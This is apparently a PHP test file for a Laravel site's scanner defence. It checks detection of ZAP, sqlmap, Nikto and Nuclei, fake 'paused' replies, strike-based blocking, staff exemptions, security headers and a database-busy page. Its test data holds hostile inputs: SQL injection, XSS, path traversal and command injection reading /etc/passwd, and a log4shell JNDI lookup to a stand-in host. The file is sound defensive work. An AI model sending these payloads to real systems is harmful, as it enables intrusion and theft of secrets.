<?php

use App\Models\BlockedDevice;
use App\Models\BlockedIp;
use App\Models\PageVisit;
use App\Models\StaffDevice;
use App\Models\User;
use App\Services\ServerErrorPage;
use App\Services\VisitorGuard;
use App\Support\DeviceId;
use Illuminate\Database\QueryException;
use Illuminate\Support\Facades\Route;

/**
 * Admin → Security: OWASP ZAP and other scanners are answered cheaply, with a
 * fake Vercel "deployment paused", and blocked; an overloaded database gives
 * a "busy" page instead of a 500.
 */

const SCANNER = 'ScannerDDDDDDDDDDDDDDDDDDDDDDDDD';
const CUSTOMER_PHONE = 'CustomerEEEEEEEEEEEEEEEEEEEEEEEE';
const ZAP_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0';

function scanFrom(?string $device, string $ip, string $method, string $url, array $data = [], string $agent = ZAP_UA)
{
    $test = test();
    $test->flushDeviceCookie();
    if ($device) {
        $test->withUnencryptedCookie(DeviceId::COOKIE, $device);
    }

    $test->withServerVariables(['REMOTE_ADDR' => $ip])->withHeaders(['User-Agent' => $agent]);

    // get()/post() send the headers and cookies; call() would not.
    return $method === 'GET' ? $test->get($url) : $test->post($url, $data);
}

it('blocks a scanner that names itself on its first request', function (string $agent) {
    scanFrom(SCANNER, '45.128.37.35', 'GET', '/', [], $agent)->assertFakePaused();

    expect(BlockedDevice::where('device_id', SCANNER)->value('source'))->toBe(BlockedIp::AUTO_SCAN)
        ->and(BlockedIp::where('ip', '45.128.37.35')->value('reason'))->toContain('Automatic: attack scan');
    scanFrom(SCANNER, '146.70.243.83', 'GET', '/faq')->assertFakePaused();
})->with([
    'OWASP ZAP' => 'Mozilla/5.0 (Windows NT 10.0) OWASP ZAP/2.15.0',
    'sqlmap' => 'sqlmap/1.8#stable (https://sqlmap.org)',
    'Nikto' => 'Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000001)',
    'Nuclei' => 'Mozilla/5.0 Nuclei - Open-source project (github.com/projectdiscovery/nuclei)',
]);

it('answers attack payloads with the fake "paused" page and blocks after 3 strikes in 10 minutes', function () {
    // What a ZAP active scan sends: the browser user agent, with payloads in the address and forms.
    scanFrom(SCANNER, '45.128.37.35', 'GET', "/faq?q=' OR '1'='1")->assertFakePaused();
    scanFrom(SCANNER, '45.128.37.35', 'POST', '/login', ['email' => '<script>alert(1)</script>', 'password' => 'x'])->assertFakePaused();
    expect(BlockedDevice::count())->toBe(0);

    scanFrom(SCANNER, '45.128.37.35', 'GET', '/track?tracking_number=../../../../etc/passwd')->assertFakePaused();

    $device = BlockedDevice::sole();
    expect($device->device_id)->toBe(SCANNER)
        ->and($device->source)->toBe(BlockedIp::AUTO_SCAN)
        ->and($device->reason)->toContain('3 attack requests in 10 minutes, latest: path traversal in tracking_number');
    expect(BlockedIp::where('ip', '45.128.37.35')->value('source'))->toBe(BlockedIp::AUTO_SCAN);

    // Every refused request is logged, the form post included.
    expect(PageVisit::where('refused_reason', 'attack')->pluck('method')->all())->toBe(['GET', 'POST', 'GET']);
});

it('recognises the usual payloads and trap paths', function (string $url) {
    scanFrom(null, '111.90.196.120', 'GET', $url)->assertFakePaused();
    expect(PageVisit::latest('id')->first()->refused_reason)->toBe('attack');
})->with([
    'SQL union' => '/faq?id=1 UNION SELECT username,password FROM users--',
    'SQL time' => '/faq?id=1;SELECT pg_sleep(5)',
    'XSS img' => '/faq?q=<img src=x onerror=alert(1)>',
    'XSS javascript:' => '/faq?next=javascript:alert(document.cookie)',
    'log4shell' => '/faq?x=${jndi:ldap://evil/a}',
    'template' => '/faq?name={{7*7}}',
    'command' => '/faq?host=127.0.0.1;cat /etc/passwd',
    '.env' => '/.env',
    '.git' => '/.git/config',
    'wp-login' => '/wp-login.php',
    'phpmyadmin' => '/phpmyadmin/index.php',
    'xmlrpc' => '/xmlrpc.php',
]);

it('leaves normal customers and their words alone', function () {
    foreach ([
        '/faq?q=oxygen tank refill',
        "/faq?q=what's the price of argon",
        '/track?tracking_number=MV-AB12CD34',
        '/faq?q=Block 1 Lot 23, Rizal St. & Bonifacio',
        '/faq?q=50% off? or 2 for 1',
    ] as $url) {
        $status = scanFrom(CUSTOMER_PHONE, '124.217.86.82', 'GET', $url, [], 'Mozilla/5.0 (Linux; Android 14) Chrome/120.0 Mobile Safari/537.36')->status();
        // Answered normally (Track redirects to its result page), never refused.
        expect([$url, in_array($status, [403, 503], true)])->toBe([$url, false]);
    }

    expect(BlockedDevice::count() + BlockedIp::count())->toBe(0);
});

it('blocks hunting for hidden pages after 30 not-found pages in a minute', function () {
    foreach (range(1, 30) as $i) {
        scanFrom(SCANNER, '185.230.125.99', 'GET', "/hidden-page-{$i}")->assertNotFound();
    }
    expect(BlockedDevice::count())->toBe(0);

    scanFrom(SCANNER, '185.230.125.99', 'GET', '/hidden-page-31')->assertNotFound();
    expect(BlockedDevice::sole()->reason)->toContain('hunting for hidden pages, 31 not found in 1 minute');
    scanFrom(SCANNER, '185.230.125.99', 'GET', '/faq')->assertFakePaused();
});

it('never traps staff devices, the payment webhook, or a local address', function () {
    $admin = User::factory()->create(['role' => 'admin']);
    StaffDevice::create(['device_id' => SCANNER, 'user_id' => $admin->id]);

    // An admin testing the site with ZAP from their own laptop.
    scanFrom(SCANNER, '124.217.86.82', 'GET', '/faq', [], 'OWASP ZAP/2.15.0')->assertOk();
    scanFrom(SCANNER, '124.217.86.82', 'GET', '/.env')->assertNotFound();

    // Airwallex's webhook body can carry anything.
    $webhook = scanFrom(null, '146.70.243.83', 'POST', '/webhooks/airwallex', ['note' => "' OR '1'='1"]);
    expect($webhook->status())->not->toBe(403);

    // 127.0.0.1 is refused but never put on the block list.
    foreach (range(1, 5) as $i) {
        scanFrom(null, '127.0.0.1', 'GET', '/.env')->assertFakePaused();
    }
    expect(BlockedDevice::count() + BlockedIp::count())->toBe(0);
});

it('adds the security headers ZAP looks for, on every page and on "Access blocked"', function () {
    putenv('APP_ENV_FORCE=1');
    $page = scanFrom(CUSTOMER_PHONE, '124.217.86.82', 'GET', '/faq', [], 'Mozilla/5.0 Chrome/120.0');
    BlockedIp::create(['ip' => '111.90.196.120', 'source' => BlockedIp::MANUAL]);
    $blocked = scanFrom(null, '111.90.196.120', 'GET', '/faq')->assertForbidden();

    foreach ([$page, $blocked] as $response) {
        $response->assertHeader('X-Content-Type-Options', 'nosniff')
            ->assertHeader('X-Frame-Options', 'SAMEORIGIN')
            ->assertHeader('Referrer-Policy', 'strict-origin-when-cross-origin')
            ->assertHeaderMissing('X-Powered-By');
        expect($response->headers->get('Permissions-Policy'))->toContain('geolocation=(self)')->toContain('camera=(self)');
        expect($response->headers->get('Content-Security-Policy'))->toContain("frame-ancestors 'self'");
    }
});

it('shows a "busy" page instead of a server error when the database is overloaded', function () {
    Route::any('/_test/db-busy', function () {
        throw new QueryException('pgsql', 'select 1', [], new PDOException('SQLSTATE[08006] [7] FATAL: Max client connections reached'));
    })->middleware('web');

    $this->get('/_test/db-busy')
        ->assertStatus(503)
        ->assertHeader(ServerErrorPage::HEADER_BUSY, '1')
        ->assertHeader('Retry-After', '10')
        ->assertSee("We're a bit busy right now", false);

    // A click inside the app (Inertia) gets the same signal, and the app retries it.
    $this->withHeaders(['X-Inertia' => 'true'])->post('/_test/db-busy')->assertStatus(503)->assertHeader(ServerErrorPage::HEADER_BUSY, '1');
    expect(file_get_contents(resource_path('js/components/server-error-modal.tsx')))->toContain("headers['x-mv-busy'] === '1'");
});

it('still shows the usual error page for real bugs', function () {
    Route::get('/_test/bug', fn () => throw new RuntimeException('a real bug'))->middleware('web');

    $this->get('/_test/bug')->assertStatus(500)->assertHeaderMissing(ServerErrorPage::HEADER_BUSY);
    expect(ServerErrorPage::databaseBusy(new RuntimeException('too many connections')))->toBeFalse();
});

it('counts attack scans on the Security page', function () {
    scanFrom(null, '111.90.196.120', 'GET', '/.env');
    $admin = User::factory()->create(['role' => 'admin']);
    $this->flushDeviceCookie();

    $this->actingAs($admin)->withServerVariables(['REMOTE_ADDR' => '8.8.4.4'])->withHeaders(['User-Agent' => 'Mozilla/5.0 Chrome/120.0'])
        ->get('/admin/settings/security?tab=visits')
        ->assertInertia(fn ($page) => $page
            ->where('protection.refused_attack', 1)
            ->where('visits.data.0.refused_reason', 'attack'));
    expect(VisitorGuard::STRIKES)->toBe(3);
});
